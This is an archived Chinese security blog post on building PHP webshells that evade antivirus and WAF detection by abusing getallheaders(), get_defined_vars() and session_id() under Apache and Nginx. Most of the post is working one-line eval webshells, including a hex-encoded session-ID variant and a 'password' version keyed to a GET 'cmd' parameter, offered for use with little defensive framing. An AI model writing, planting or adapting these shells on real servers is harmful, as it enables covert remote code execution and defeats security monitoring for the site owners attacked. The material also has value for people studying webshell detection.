---
title: PHP利用Apache、Nginx的特性实现免杀Webshell | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/apache-nginx-webshell
published_at: '2019-01-25'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- apache
- nginx
- shell
- bypass
summary: getdefinedvars()、getallheaders()是两个特性函数，我们可以通过这两个函数来构造我们的webshell。
license: 版权归原作者所有
content_hash: sha256:3d443a133dea2036d3352b69dd1ecd8b8f4a9cf15014e6676ce1ca8223e3bec3
---

> **原文标题**：PHP利用Apache、Nginx的特性实现免杀Webshell | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/apache-nginx-webshell>
> **发布日期**：2019-01-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[bypass](/categories/bypass/)

# PHP利用Apache、Nginx的特性实现免杀Webshell

getdefinedvars()、getallheaders()是两个特性函数，我们可以通过这两个函数来构造我们的webshell。

Y4er2019年1月25日1 分钟阅读

[#apache](/tags/apache/)[#nginx](/tags/nginx/)[#shell](/tags/shell/)[#bypass](/tags/bypass/)

文章目录

[apache环境](#apache环境)[apache和nginx环境通用](#apache和nginx环境通用)[给shell加密码](#给shell加密码)

`get_defined_vars()`、`getallheaders()`是两个特性函数，我们可以通过这两个函数来构造我们的webshell。

前几天看到的，一直忘记写，填坑。

| 环境 | 函数 | 用法 |
| --- | --- | --- |
| nginx | `get_defined_vars()` | 返回由所有已定义变量所组成的数组 |
| apache | `getallheaders()` | 获取全部 HTTP 请求头信息 |

## apache环境

```php
<?php
eval(next(getallheaders()));
?>
```

![image.jpg](./images/01.webp)

## apache和nginx环境通用

```php
<?php
eval(implode(reset(get_defined_vars())));
?>
```

![image.jpg](./images/02.webp)

另外一种通过执行伪造的sessionid值，进行任意代码执行。

```php
<?php
eval(hex2bin(session_id(session_start())));
?>
```

![image.jpg](./images/03.webp)

`706870696e666f28293b`这个是`phpinfo();`的hex编码。

## 给shell加密码

```php
<?php eval(get_defined_vars()['_GET']['cmd']);?>
```

[← 上一篇**Ubuntu Dirty Sock 本地权限提升**](/posts/ubuntu-dirty-sock/)

[下一篇 →**Python模块学习之Logging日志模块**](/posts/python-logging/)

Continue reading

## 相关文章

[bypass](/categories/bypass/)2019年8月12日2 分钟阅读

## [PHP Webshell Bypass](/posts/webshell-bypass/)

可以发现的规律是当已经定义的变量和循环的变量名一致时，D盾就不是那么敏感了。

[#bypass](/tags/bypass/)

[→](/posts/webshell-bypass/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月26日2 分钟阅读

## [Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入](/posts/mxsecurity-command-injection-and-hardcoded-credential/)

登录ssh 用admin用户登录只有一个cli程序，不是bash，需要挂载vmdk修改/etc/shadow文件，改掉user1用户的密码。

[#bypass](/tags/bypass/)[#python](/tags/python/)[#jwt](/tags/jwt/)[#RCE](/tags/RCE/)

[→](/posts/mxsecurity-command-injection-and-hardcoded-credential/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)
